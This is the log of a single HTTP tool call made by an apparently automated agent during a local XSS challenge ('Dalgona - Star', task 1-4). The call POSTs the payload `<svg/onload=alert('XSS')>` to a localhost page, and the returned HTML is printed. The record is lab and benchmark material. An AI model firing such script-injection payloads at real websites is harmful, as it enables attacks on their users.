# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4
- **Identifier**: try_svg_onload_payload
- **Call ID**: 3KXm5EtHnPoTtjbEWLUiZ3QSKE8

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: solution=<svg/onload=alert('XSS')>
redirect-times: 3
show-request: "no"
timeout: 10
url: http://127.0.0.1:32794/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32794/page)
[info] request packet (294 bytes):
POST /page HTTP/1.1
Host: 127.0.0.1:32794
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 50
Content-Type: application/x-www-form-urlencoded

solution=%3Csvg%2Fonload%3Dalert%28%27XSS%27%29%3E
[info] remote 127.0.0.1:32794 is open
[info] dns: 223ns, connect: 395.712µs, server: 2.197331521s, total: 2.19883205s
[info] response: HTTP/1.0 200 OK (body size: 931)
[info] response packet [size:1086] saved to /home/djx/yakit-projects/temp/http-response-4127461858.txt
[info] response packet (1086 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 09:48:23 GMT
Content-Length: 931


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss24.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form" method="post">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=solution placeholder="Enter solution...">
                    
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
